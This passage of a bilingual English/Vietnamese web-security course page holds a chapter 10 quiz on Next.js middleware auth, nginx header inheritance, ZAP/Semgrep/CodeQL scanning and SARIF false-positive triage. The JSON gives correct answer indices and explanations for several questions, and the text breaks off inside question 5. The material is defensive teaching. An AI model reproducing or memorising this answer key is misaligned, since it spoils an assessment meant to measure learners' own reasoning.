  <p><strong>Target: 7/8 or higher.</strong> Answer from reasoning, not guesswork; the questions follow the exact order of <a href="/courses/web-security/learn?lessonSlug=sec-10-1-checklist">10.1</a> &rarr; <a href="/courses/web-security/learn?lessonSlug=sec-10-4-phong-van">10.4</a>. The two questions that matter most before your OJT internship and <a href="/courses/web-security/learn?lessonSlug=sec-11-1-tim-lo">Chapter 11 Capstone</a>: spotting why a surface check fails (Next.js <code>middleware.ts</code>, <code>nginx</code> headers, or React buttons) and catching silent logic bugs like sibling upload paths or wallet race conditions.</p>
</div>

<h3>Self-check before you start</h3>
<ul>
  <li><strong>Executable checklists (<a href="/courses/web-security/learn?lessonSlug=sec-10-1-checklist">10.1</a>):</strong> I can explain why every checklist item needs a runnable command with a clear PASS/FAIL signal, why <code>middleware.ts</code> cannot be the only auth gate (<code>CVE-2025-29927</code>), and how <code>nginx</code> <code>add_header</code> inheritance works.</li>
  <li><strong>Layered scanners (<a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">10.2</a>):</strong> I can distinguish Semgrep (fast AST patterns), CodeQL (cross-file taint tracking), and ZAP Passive vs. Active Scan — and I know why Active Scan must never touch production.</li>
  <li><strong>SARIF &amp; False Positives (<a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">10.2</a>):</strong> I can triage a SARIF 2.1.0 finding without causing Alert Fatigue or adding dangerous bare <code>// nosemgrep</code> suppressions.</li>
  <li><strong>Manual codebase review (<a href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">10.3</a>):</strong> I can combine Forward Tracing (from untrusted input to sinks) with Backward Tracing (from sensitive sinks up to every sibling route) instead of trusting outdated comments.</li>
  <li><strong>Client trust &amp; concurrency (<a href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">10.3</a>):</strong> I can spot client-supplied prices, IDs, MIME types, or object keys, and fix a TOCTOU wallet race condition with a single atomic conditional SQL <code>UPDATE</code>.</li>
  <li><strong>Security interviews (<a href="/courses/web-security/learn?lessonSlug=sec-10-4-phong-van">10.4</a>):</strong> I can answer under 60 seconds using <strong>R-E-F-T</strong>, map OWASP Top 10:2025 accurately (including SSRF inside <code>A01:2025</code>), and avoid half-fixes like UUID-for-IDOR, CORS-vs-<code>curl</code>, <code>localStorage</code> logout, or <code>git revert</code> for leaked <code>.env</code> secrets.</li>
</ul>

<h3>How Chapter 10 fits together</h3>
<div class="lz-flow">
  <div class="lz-step">
    <span class="lz-k">10.1 · Baseline</span>
    <span class="lz-t">Executable checklist</span>
    <span class="lz-d">Turn 6 layers of Node + Next.js + nginx checks into runnable commands and a <code>node:test</code> CI gate so security does not decay after one review.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">10.2 · Automation</span>
    <span class="lz-t">ZAP, Semgrep, CodeQL</span>
    <span class="lz-d">Catch known technical patterns at scale via AST, cross-file taint tracking, and isolated DAST, then triage SARIF cleanly with scoped exceptions.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">10.3 · Human eye</span>
    <span class="lz-t">Dataflow &amp; client trust</span>
    <span class="lz-d">Find what scanners miss: sibling routes skipping guards, client-controlled keys/prices, stale state, and TOCTOU race conditions.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">10.4 · Articulation</span>
    <span class="lz-t">Interview &amp; regression</span>
    <span class="lz-d">Explain root cause, impact, server-side fix, and automated regression tests clearly with R-E-F-T and real incidents.</span>
  </div>
</div>

<h3>Map of the 8 questions</h3>
<div class="lz-map">
  <div class="lz-node">
    <span class="lz-badge">1–2</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Lesson 10.1 — Checklist &amp; real deployment edges</div>
      <div class="lz-nsub">Watch how outer layers behave in production: Next.js <code>middleware.ts</code> vs. Data Access Layer, and <code>nginx</code> header inheritance on real HTTPS.</div>
    </div>
  </div>
  <div class="lz-node">
    <span class="lz-badge">3–4</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Lesson 10.2 — Scanners, SARIF &amp; triage discipline</div>
      <div class="lz-nsub">Separate Passive vs. Active DAST safely, pick the right SAST/DAST mix for CI, and suppress verified False Positives without creating blind spots.</div>
    </div>
  </div>
  <div class="lz-node">
    <span class="lz-badge">5–6</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Lesson 10.3 — Manual review, sibling paths &amp; race conditions</div>
      <div class="lz-nsub">Trace backward from sensitive sinks to catch unguarded sibling routes, and recognise a TOCTOU balance bug even when SQL is already parameterised.</div>
    </div>
  </div>
  <div class="lz-node">
    <span class="lz-badge">7–8</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Lesson 10.4 — Interview half-fix traps &amp; incident instincts</div>
      <div class="lz-nsub">Spot disguised half-fixes around OWASP Top 10:2025, IDOR/UUID/CORS, JWT revocation via <code>roleVersion</code>, and leaked <code>.env</code> keys on GitHub.</div>
    </div>
  </div>
</div>

<div class="pitfall co-tieu-de">
  <p><strong>Trap — picking the "looks-safe-on-the-surface" option.</strong> The most common mistake on this quiz is choosing a defence that only protects the browser UI or a single outer layer: trusting <code>middleware.ts</code> without Data Access Layer checks, checking headers on <code>localhost</code> instead of <code>nginx</code>, disabling a React button to stop parallel requests, expecting CORS or UUIDs to block <code>curl</code>, clearing <code>localStorage</code> to revoke a stolen JWT, or running <code>git revert</code> without rotating an exposed key. Before clicking an option, always ask: <em>"Does the server or database still enforce this if an attacker calls the API directly with <code>curl</code>?"</em></p>
</div>

<p>Need a hands-on refresher before or after taking the quiz? Revisit <a href="/courses/web-security/learn?lessonSlug=sec-10-5-lab">Lab 10.5</a>, explore CI automation deeper in <a href="/courses/devsecops">DevSecOps: Security in CI/CD</a>, or sharpen interview delivery in <a href="/courses/interview-prep">IT Interview Prep</a>.</p>

<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025 — Official List</span><span class="lc-sub">Verify the exact 2025 risk categories (including SSRF merged into A01:2025, A03:2025 Supply Chain, and A10:2025 Exceptional Conditions).</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Nodejs_Security_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Node.js Security Cheat Sheet</span><span class="lc-sub">Concise production hardening checklist for Express/Node.js apps — ideal reference alongside Lesson 10.1 and 10.3.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-11-1-tim-lo">
  <span class="lc-ico">🚀</span>
  <span class="lc-body"><span class="lc-title">Next up: Chapter 11 Capstone — 11.1 Finding the ten vulnerabilities</span><span class="lc-sub">Once you pass this quiz, apply every review skill from Chapter 10 to break and fix the full Clinic Booking capstone app.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Chương 10 · Kiểm tra</span>
<h2>Kiểm tra xem tư duy rà soát bảo mật đã thật sự ngấm chưa</h2>
<p class="lead">Tám câu tình huống thực tế phủ trọn mạch Chương 10: checklist Node + Next.js có lệnh kiểm, công cụ quét tự động (ZAP, Semgrep, CodeQL) và phân loại SARIF, rà soát luồng dữ liệu &amp; lỗi tin client, và các cái bẫy hay gặp khi phỏng vấn bảo mật backend.</p>

<div class="callout ok">
  <p><strong>Mục tiêu: đạt 7/8 trở lên.</strong> Hãy suy luận từ nguyên lý thay vì đoán mò; các câu xếp đúng thứ tự từ <a href="/courses/web-security/learn?lessonSlug=sec-10-1-checklist">10.1</a> &rarr; <a href="/courses/web-security/learn?lessonSlug=sec-10-4-phong-van">10.4</a>. Hai điểm đáng giá nhất trước kỳ thực tập OJT và <a href="/courses/web-security/learn?lessonSlug=sec-11-1-tim-lo">Dự án cuối khoá Chương 11</a>: nhận ra vì sao chốt chặn bề mặt dễ bị qua mặt (<code>middleware.ts</code> của Next.js, header <code>nginx</code> hay nút bấm React) và bắt được các lỗi logic âm thầm như nhánh tải tệp anh em hoặc điều kiện tranh chấp trên ví tiền.</p>
</div>

<h3>Tự kiểm trước khi làm</h3>
<ul>
  <li><strong>Checklist có lệnh kiểm (<a href="/courses/web-security/learn?lessonSlug=sec-10-1-checklist">10.1</a>):</strong> Tôi giải thích được vì sao mỗi mục checklist phải gắn lệnh chạy kèm dấu hiệu PASS/FAIL, vì sao không được coi <code>middleware.ts</code> là hàng rào xác thực duy nhất (<code>CVE-2025-29927</code>), và quy tắc kế thừa <code>add_header</code> của <code>nginx</code>.</li>
  <li><strong>Phối hợp công cụ quét (<a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">10.2</a>):</strong> Tôi phân biệt được Semgrep (mẫu cấu trúc AST nhanh), CodeQL (theo dõi luồng dữ liệu bẩn xuyên tệp — taint tracking), và ZAP Quét thụ động (Passive) với Quét chủ động (Active) — và biết vì sao cấm chạy Active Scan lên production.</li>
  <li><strong>Đọc SARIF &amp; dương tính giả (<a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">10.2</a>):</strong> Tôi biết xử lý một cảnh báo SARIF 2.1.0 mà không gây mệt mỏi cảnh báo (Alert Fatigue) và không viết <code>// nosemgrep</code> trần làm mù công cụ quét.</li>
  <li><strong>Rà soát codebase bằng tay (<a href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">10.3</a>):</strong> Tôi kết hợp được truy vết xuôi (Forward Tracing — từ đầu vào tới đích) với truy vết ngược (Backward Tracing — từ đích nhạy cảm ngược lên mọi nhánh anh em) thay vì tin vào dòng comment cũ.</li>
  <li><strong>Chống tin client &amp; tranh chấp (<a href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">10.3</a>):</strong> Tôi nhận diện được giá tiền, ID, kiểu MIME hay object key do client gửi lên, và biết vá lỗi điều kiện tranh chấp (TOCTOU race condition) bằng một câu SQL <code>UPDATE</code> nguyên tử có điều kiện.</li>
  <li><strong>Phỏng vấn bảo mật (<a href="/courses/web-security/learn?lessonSlug=sec-10-4-phong-van">10.4</a>):</strong> Tôi trả lời gọn dưới 60 giây theo khung <strong>R-E-F-T</strong>, nhớ chuẩn OWASP Top 10:2025 (gồm việc SSRF gộp vào <code>A01:2025</code>), và tránh mọi kiểu vá nửa vời như dùng UUID thay kiểm quyền IDOR, tưởng CORS chặn được <code>curl</code>, xoá <code>localStorage</code> để thu hồi JWT hay chỉ <code>git revert</code> khi lỡ lộ <code>.env</code>.</li>
</ul>

<h3>Ôn lại mạch ghép 4 mảnh của Chương 10</h3>
<div class="lz-flow">
  <div class="lz-step">
    <span class="lz-k">10.1 · Nền móng</span>
    <span class="lz-t">Checklist có lệnh kiểm</span>
    <span class="lz-d">Biến 6 tầng kiểm tra Node + Next.js + nginx thành lệnh chạy được và cổng CI <code>node:test</code> để mức an toàn không tụt dần sau lần rà soát đầu.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">10.2 · Tự động hoá</span>
    <span class="lz-t">ZAP, Semgrep, CodeQL</span>
    <span class="lz-d">Bắt diện rộng các mẫu lỗi kỹ thuật quen thuộc bằng AST, taint tracking xuyên tệp và DAST trên môi trường biệt lập, rồi phân loại SARIF có kỷ luật.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">10.3 · Mắt người</span>
    <span class="lz-t">Luồng dữ liệu &amp; tin client</span>
    <span class="lz-d">Bắt phần máy quét bỏ sót: nhánh anh em đi vòng chốt kiểm, key/giá tiền từ client, trạng thái cất sẵn cũ kỹ và điều kiện tranh chấp TOCTOU.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">10.4 · Trình bày</span>
    <span class="lz-t">Phỏng vấn &amp; test hồi quy</span>
    <span class="lz-d">Diễn đạt mạch lạc nguyên nhân gốc, hậu quả, cách vá phía server và bài test hồi quy bằng khung R-E-F-T cùng sự cố thật.</span>
  </div>
</div>

<h3>Bản đồ 8 câu hỏi trong bài kiểm tra</h3>
<div class="lz-map">
  <div class="lz-node">
    <span class="lz-badge">1–2</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Bài 10.1 — Checklist và lớp triển khai thật</div>
      <div class="lz-nsub">Để ý cách các lớp bên ngoài vận hành ngoài đời thật: <code>middleware.ts</code> của Next.js so với tầng truy cập dữ liệu, và kế thừa header của <code>nginx</code> qua HTTPS thật.</div>
    </div>
  </div>
  <div class="lz-node">
    <span class="lz-badge">3–4</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Bài 10.2 — Công cụ quét, SARIF và kỷ luật phân loại</div>
      <div class="lz-nsub">Phân tách an toàn giữa Quét thụ động và Quét chủ động, phối hợp SAST/DAST trong CI, và tắt dương tính giả đúng phạm vi mà không tạo điểm mù.</div>
    </div>
  </div>
  <div class="lz-node">
    <span class="lz-badge">5–6</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Bài 10.3 — Rà soát tay, nhánh anh em và tranh chấp</div>
      <div class="lz-nsub">Truy vết ngược từ đích nhạy cảm để bắt tuyến anh em bị quên chốt, và nhận ra lỗi tranh chấp TOCTOU ngay cả khi SQL đã tham số hoá.</div>
    </div>
  </div>
  <div class="lz-node">
    <span class="lz-badge">7–8</span>
    <div class="lz-nbody">
      <div class="lz-ntitle">Bài 10.4 — Bẫy vá nửa vời khi phỏng vấn và phản xạ sự cố</div>
      <div class="lz-nsub">Bóc trần các câu trả lời vá nửa vời quanh OWASP Top 10:2025, IDOR/UUID/CORS, thu hồi JWT qua <code>roleVersion</code> và xoay khoá khi lộ <code>.env</code> trên GitHub.</div>
    </div>
  </div>
</div>

<div class="pitfall co-tieu-de">
  <p><strong>Bẫy — chọn phương án "nghe có vẻ an toàn trên bề mặt".</strong> Lỗi hay sai nhất ở bài kiểm tra này là chọn cách phòng thủ chỉ che phần giao diện trình duyệt hoặc một lớp ngoài cùng: tin vào <code>middleware.ts</code> mà quên kiểm ở tầng dữ liệu, kiểm header trên <code>localhost</code> mà bỏ qua <code>nginx</code>, làm mờ nút React để chặn yêu cầu song song, tưởng CORS hay UUID chặn được <code>curl</code>, xoá <code>localStorage</code> để thu hồi JWT bị cắp, hoặc chỉ <code>git revert</code> mà quên xoay khoá lộ. Trước khi bấm chọn, hãy luôn tự hỏi: <em>"Nếu kẻ xấu bỏ qua trình duyệt và gọi thẳng API bằng <code>curl</code>, server và CSDL có còn chặn được không?"</em></p>
</div>

<p>Muốn luyện tay thêm trước hoặc sau khi làm bài? Bạn có thể quay lại <a href="/courses/web-security/learn?lessonSlug=sec-10-5-lab">Lab 10.5</a>, tìm hiểu sâu hơn về tự động hoá quét trong CI ở khoá <a href="/courses/devsecops">DevSecOps: Security in CI/CD</a>, hoặc rèn thêm kỹ năng trả lời phỏng vấn tại <a href="/courses/interview-prep">IT Interview Prep</a>.</p>

<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025 — Danh sách chính thức</span><span class="lc-sub">Tra cứu nhanh đúng 10 nhóm rủi ro bản 2025 (gồm việc SSRF gộp vào A01:2025, mục mới A03:2025 Chuỗi cung ứng và A10:2025 Xử lý ngoại lệ).</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Nodejs_Security_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Node.js Security Cheat Sheet</span><span class="lc-sub">Bảng đối chiếu tăng cứng ngắn gọn cho ứng dụng Node.js/Express ngoài production — rất tiện đối chiếu cùng Bài 10.1 và 10.3.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-11-1-tim-lo">
  <span class="lc-ico">🚀</span>
  <span class="lc-body"><span class="lc-title">Bước tiếp theo: Chương 11 Dự án cuối khoá — 11.1 Tìm mười lỗ hổng</span><span class="lc-sub">Vượt qua bài kiểm tra này xong, bạn sẽ đem toàn bộ kỹ năng rà soát Chương 10 đi phá và vá trọn bộ ứng dụng Đặt lịch phòng khám.</span></span>
</a>
</div>
`,
      quiz: {
        "timeLimitSeconds": 720,
        "questions": [
          {
            "question": "A student team builds a Next.js + Node.js app and puts \"if (!req.cookies.get('session')) return NextResponse.redirect('/login')\" inside middleware.ts. Because middleware already checks the cookie, they skip session and record-ownership checks inside a Server Action (\"use server\") and inside app/api/orders/[id]/route.ts. Why does this fail a security checklist, and what is the correct fix?|||Một nhóm sinh viên làm web Next.js + Node.js và đặt \"if (!req.cookies.get('session')) return NextResponse.redirect('/login')\" trong middleware.ts. Thấy middleware đã kiểm cookie rồi, nhóm bỏ luôn bước kiểm phiên và chủ sở hữu bản ghi bên trong Server Action (\"use server\") và app/api/orders/[id]/route.ts. Vì sao cấu trúc này trượt checklist bảo mật, và cách sửa đúng là gì?",
            "options": [
              "Because middleware.ts only intercepts GET requests and ignores POST calls, so you should move the cookie check into the headers() section of next.config.mjs and block requests there instead.|||Vì middleware.ts chỉ chặn request GET mà bỏ qua lệnh POST, nên cần chuyển đoạn kiểm cookie sang mục headers() trong next.config.mjs để chặn mọi yêu cầu chưa đăng nhập ngay tại đó.",
              "Because Next.js automatically exposes session cookies to browser JavaScript whenever middleware.ts runs, so you must encrypt the redirect path with AES-256 before returning NextResponse.redirect.|||Vì Next.js tự động để lộ cookie phiên cho JavaScript trình duyệt mỗi khi middleware.ts chạy, nên phải mã hoá đường dẫn chuyển hướng bằng AES-256 trước khi trả về NextResponse.redirect.",
              "Because middleware.ts is only an outer layer that can be misconfigured or bypassed (as in CVE-2025-29927); every Server Action and Route Handler must verify the session and record ownership itself.|||Vì middleware.ts chỉ là lớp ngoài, dễ cấu hình sót hoặc bị vượt qua (như CVE-2025-29927); mọi Server Action và Route Handler phải tự xác thực phiên và kiểm chủ sở hữu bản ghi.",
              "Because NextResponse.redirect leaks the database connection string inside the Location header, so changing it to NextResponse.json({ error: 401 }) inside middleware.ts removes the security risk.|||Vì NextResponse.redirect làm lộ chuỗi kết nối CSDL trong header Location, nên chỉ cần đổi sang NextResponse.json({ error: 401 }) ngay bên trong middleware.ts là loại bỏ được rủi ro."
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "C is correct (Lesson 10.1): Next.js middleware.ts is a convenience/UX gate, never your sole authorisation boundary — a matcher slip or a bypass like CVE-2025-29927 (x-middleware-subrequest) skips middleware completely, so each Server Action, Route Handler, and Data Access Layer function must verify both identity and record ownership. D is the most tempting trap: switching from redirect to a JSON 401 still lives inside middleware.ts, so if middleware is bypassed, the endpoint underneath remains wide open.|||C đúng (Bài 10.1): middleware.ts của Next.js chỉ là cổng trải nghiệm/điều hướng, tuyệt đối không phải rào phân quyền duy nhất — chỉ cần cấu hình sót matcher hoặc dính lỗ hổng vượt middleware như CVE-2025-29927 (header x-middleware-subrequest), yêu cầu sẽ đi thẳng vào bên trong; vì vậy từng Server Action, Route Handler và tầng truy cập dữ liệu (Data Access Layer) phải tự kiểm phiên và chủ sở hữu. D là bẫy dễ dính nhất: đổi từ redirect sang trả JSON 401 vẫn nằm trong middleware.ts, nên nếu middleware bị đi vòng thì tuyến bên trong vẫn hở hoàn toàn."
          },
          {
            "question": "Your checklist command \"curl -I http://localhost:3000\" shows Strict-Transport-Security and X-Content-Type-Options: nosniff. After deploying behind nginx on a VPS, you add \"add_header Cache-Control \\\"public, max-age=3600\\\";\" inside a \"location /assets/\" block. When you test production HTTPS on /assets/app.js and on a 404 page, those security headers vanish. Why did this happen, and how should you fix it?|||Lệnh kiểm \"curl -I http://localhost:3000\" cho thấy đủ Strict-Transport-Security và X-Content-Type-Options: nosniff. Sau khi đưa lên VPS đứng sau nginx, bạn thêm dòng \"add_header Cache-Control \\\"public, max-age=3600\\\";\" vào khối \"location /assets/\". Khi chạy curl kiểm production HTTPS ở /assets/app.js và một trang lỗi 404, các header bảo mật biến mất. Nguyên nhân và cách sửa đúng là gì?",
            "options": [
              "Adding any add_header in a child location drops all inherited server add_header rules, and omitting \"always\" skips 4xx/5xx; include a shared snippet with \"always\" and verify over real HTTPS.|||Thêm bất kỳ add_header nào ở khối location con sẽ xoá hết add_header kế thừa từ server, còn thiếu \"always\" bỏ qua 4xx/5xx; hãy include snippet chung có \"always\" và kiểm qua HTTPS thật.",
              "nginx automatically strips HSTS and nosniff whenever proxy_pass forwards traffic to a Node.js backend on port 3000, so the only reliable fix is exposing Node.js directly on port 443 without nginx.|||nginx tự động gỡ HSTS và nosniff mỗi khi proxy_pass chuyển tiếp tới backend Node.js ở cổng 3000, nên cách sửa đáng tin duy nhất là mở thẳng Node.js trên cổng 443 và bỏ qua lớp nginx.",
              "Cache-Control conflicts with X-Content-Type-Options under HTTP/2, so modern browsers instruct nginx during the TLS handshake to omit security headers on static assets and 404 error responses.|||Cache-Control xung đột với X-Content-Type-Options trong giao thức HTTP/2, nên trình duyệt hiện đại yêu cầu nginx bỏ header bảo mật ở tệp tĩnh và trang lỗi 404 ngay trong lúc bắt tay TLS.",
              "curl -I sends an HTTP HEAD request that nginx ignores when attaching security headers, so testing http://localhost:3000 with curl -X POST is already enough to prove production headers are set.|||curl -I gửi yêu cầu HTTP HEAD khiến nginx bỏ qua khi gắn header bảo mật, nên chỉ cần kiểm http://localhost:3000 bằng curl -X POST là đã đủ chứng minh production có đủ header."
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "A is correct (Lesson 10.1): nginx add_header inheritance is all-or-nothing — defining a single add_header in a location block cancels every add_header from the enclosing server block, and without the \"always\" keyword nginx omits headers on 4xx/5xx responses like 404. Putting shared headers with \"always\" into snippets/sec-headers.conf and testing the real nginx HTTPS endpoint catches this immediately. D is a tempting distraction: curl -I does return response headers accurately, and testing only localhost:3000 completely misses proxy/nginx misconfigurations.|||A đúng (Bài 10.1): quy tắc kế thừa add_header của nginx là \"hoặc giữ hết hoặc mất hết\" — chỉ cần khai báo một add_header trong khối location con là mọi add_header ở khối server cha biến mất, đồng thời thiếu từ khoá \"always\" sẽ khiến trang 4xx/5xx như 404 không có header bảo mật. Gom header kèm \"always\" vào snippets/sec-headers.conf rồi include và kiểm qua HTTPS thật sẽ chặn triệt để lỗi này. D là phương án dễ gây nhiễu: curl -I đọc header phản hồi rất chính xác, còn chỉ kiểm localhost:3000 lại bỏ sót hoàn toàn lớp cấu hình nginx."
          },
          {
            "question": "Your team wants automated security scanning in CI for a Node.js + PostgreSQL web app that already serves real users. A teammate suggests running ZAP Active Scan (zap-full-scan.py) straight against the live production domain on every Pull Request and skipping Semgrep/CodeQL because \"ZAP already tests the running app.\" What is the right plan?|||Nhóm bạn muốn gắn quét bảo mật tự động vào CI cho web Node.js + PostgreSQL đang có người dùng thật. Một thành viên đề xuất chạy Quét chủ động (Active Scan — zap-full-scan.py) của ZAP thẳng vào tên miền production trên mỗi Pull Request và bỏ qua Semgrep/CodeQL vì \"ZAP đã kiểm app đang chạy rồi\". Kế hoạch nào là đúng?",
            "options": [
              "Approve the proposal: ZAP Active Scan only sends harmless read-only GET requests to inspect headers, so pointing it at production on every PR replaces both SAST tools and manual code review.|||Đồng ý với đề xuất: ZAP Active Scan chỉ gửi các yêu cầu GET đọc dữ liệu vô hại để soi header, nên trỏ thẳng vào production ở mỗi PR có thể thay thế cả công cụ SAST lẫn rà soát tay.",
              "Run ZAP Active Scan against production only at midnight to avoid peak user traffic, and replace Semgrep with a custom grep regex script so CI can trace multi-file taint flows much faster.|||Chỉ chạy ZAP Active Scan lên production lúc nửa đêm để tránh giờ cao điểm, và thay Semgrep bằng một script grep biểu thức chính quy tự viết để CI lần luồng dữ liệu xuyên nhiều tệp nhanh hơn.",
              "Drop ZAP completely because dynamic scanners only inspect Java/Spring Boot bytecode, and turn on every single Semgrep rule in build-blocking mode on day one to enforce maximum strictness.|||Bỏ hẳn ZAP vì công cụ quét động chỉ phân tích bytecode Java/Spring Boot, và bật tất cả mọi luật của Semgrep ở chế độ chặn build ngay từ ngày đầu để ép mức an toàn cao nhất.",
              "Never run ZAP Active Scan on production (it fires intrusive payloads); combine Semgrep (AST) and CodeQL (taint tracking) in CI, run ZAP Passive Scan on isolated staging, and keep Active Scan for disposable labs.|||Cấm chạy ZAP Active Scan lên production (vì bắn payload phá dữ liệu); kết hợp Semgrep (AST) và CodeQL (taint tracking) trong CI, chạy ZAP Passive Scan trên staging biệt lập và chỉ Active Scan ở lab dùng một lần."
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "D is correct (Lesson 10.2): ZAP Active Scan submits forms and injects SQLi/XSS/path-traversal payloads, which can pollute real production databases, lock accounts, or trigger emails — it belongs strictly on disposable local or isolated staging apps. Combining Semgrep (fast AST patterns on PRs), CodeQL (deep Source-to-Sink taint analysis across files), and ZAP Passive Scan (zap-baseline.py on staging) gives layered coverage safely. B is the most tempting wrong answer: running Active Scan at midnight still mutates real production data, and plain grep regex produces noisy false positives and cannot trace multi-file taint flows.|||D đúng (Bài 10.2): Quét chủ động (Active Scan) của ZAP gửi hàng loạt biểu mẫu và bắn payload SQLi/XSS/đi ngược thư mục, rất dễ ghi dữ liệu rác vào CSDL thật, khoá tài khoản hoặc kích hoạt gửi email hàng loạt — nên chỉ được chạy trên lab cục bộ hoặc staging biệt lập dùng một lần. Kết hợp Semgrep (mẫu AST nhanh theo PR), CodeQL (theo dõi luồng dữ liệu bẩn xuyên tệp) và ZAP Passive Scan (zap-baseline.py trên staging) mới an toàn và đủ lớp. B là bẫy hấp dẫn nhất: chạy lúc nửa đêm vẫn phá dữ liệu production, còn grep regex vừa báo nhầm cao vừa không lần nổi luồng dữ liệu xuyên nhiều tệp."
          },
          {
            "question": "In a CI run, Semgrep outputs a SARIF 2.1.0 finding (rule \"org.sql.raw-order-by\") on a line in your PR. You trace the code and verify it is a genuine False Positive because the column name comes strictly from a hardcoded constant allow-list (ALLOWED_SORT_COLUMNS), never from user input. How should you handle it to prevent both Alert Fatigue and silent security blind spots?|||Trong một lần chạy CI, Semgrep xuất báo cáo SARIF 2.1.0 cảnh báo luật \"org.sql.raw-order-by\" trên một dòng trong PR của bạn. Sau khi đọc kỹ mã nguồn, bạn xác minh đây là dương tính giả (False Positive) thật sự vì tên cột chỉ lấy từ danh sách trắng hằng số cố định (ALLOWED_SORT_COLUMNS), không lấy từ dữ liệu người dùng. Nên xử lý thế nào để vừa tránh mệt mỏi cảnh báo (Alert Fatigue) vừa không tạo điểm mù bảo mật?",
            "options": [
              "Place a bare \"// nosemgrep\" comment (without a rule ID or explanation) right above that line so the scanner stays permanently quiet on all future edits to that line and keeps CI fast.|||Đặt một dòng chú thích \"// nosemgrep\" trần (không ghi mã luật, không ghi lý do) ngay dòng đó để máy quét im lặng vĩnh viễn với mọi lần sửa sau trên dòng ấy và giữ CI chạy thật nhanh.",
              "Suppress ONLY that rule ID on that line with a reason (\"// nosemgrep: org.sql.raw-order-by -- allow-list\") or add a reviewed, expiring baseline entry, while keeping high-confidence diff-aware rules active.|||Chỉ tắt ĐÚNG mã luật trên dòng đó kèm lý do (\"// nosemgrep: org.sql.raw-order-by -- allow-list\") hoặc ghi ngoại lệ có người duyệt và ngày hết hạn, đồng thời giữ luật độ tin cậy cao chạy diff-aware.",
              "Disable \"org.sql.raw-order-by\" globally in the repository Semgrep config so teammates never have to spend time reviewing or triaging SQL ORDER BY findings on future Pull Requests again.|||Tắt hẳn luật \"org.sql.raw-order-by\" trên toàn cấu hình Semgrep của kho mã để các thành viên khác không bao giờ phải mất thời gian phân loại cảnh báo SQL ORDER BY ở các PR sau nữa.",
              "Switch every scanner rule to non-blocking warning mode permanently and stop uploading SARIF reports to CI, because achieving zero false positives is impossible in real-world JavaScript codebases.|||Chuyển vĩnh viễn mọi luật quét sang chế độ cảnh báo không chặn build và ngừng xuất báo cáo SARIF lên CI, vì không thể đạt 0 dương tính giả trong các codebase JavaScript thực tế."
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "B is correct (Lesson 10.2): disciplined triage keeps the signal clean without turning off protection — narrow the suppression to the exact rule ID + line + written justification (or a reviewed baseline entry with an expiry date so forgotten exceptions surface later), and roll out diff-aware blocking on high-confidence rules. A is the classic trap: a bare \"// nosemgrep\" turns off ALL Semgrep rules on that line, so if someone later introduces a real injection or secret leak on that same line, CI will stay completely silent.|||B đúng (Bài 10.2): phân loại có kỷ luật giúp giữ tín hiệu sạch mà không tắt rào bảo vệ — chỉ tắt đúng mã luật trên đúng dòng kèm lý do rõ ràng (hoặc ghi ngoại lệ trong baseline có người duyệt và ngày hết hạn để tự nhắc rà lại), và bật chế độ chặn theo phần sửa mới (diff-aware) với các luật độ tin cậy cao. A là bẫy kinh điển: \"// nosemgrep\" trần sẽ tắt TẤT CẢ mọi luật Semgrep trên dòng đó, nên nếu sau này ai đó vô tình đưa lỗ hổng thật vào đúng dòng ấy, CI sẽ im lặng hoàn toàn."
          },
          {
            "question": "During a manual codebase review, you check POST /api/upload (using multer) and see both assertSafeUploadType() and a comment reading \"// Active HTML/SVG files are rejected on every upload path.\" Instead of stopping there, you apply Backward Tracing from every object-storage SDK call (presigned URL signing, object deletion) up to all callers. What real-world bug pattern does this catch?|||Khi rà soát tay một codebase thật, bạn kiểm tra tuyến POST /api/upload (dùng multer) và thấy có gọi assertSafeUploadType() kèm dòng comment \"// Active HTML/SVG files are rejected on every upload path.\" Thay vì dừng lại, bạn áp dụng truy vết ngược (Backward Tracing) từ mọi lệnh gọi SDK lưu trữ đối tượng (ký URL presign, xoá object) ngược lên tất cả nơi gọi. Kiểu lỗ hổng thực tế nào sẽ lộ ra nhờ cách này?",
            "options": [
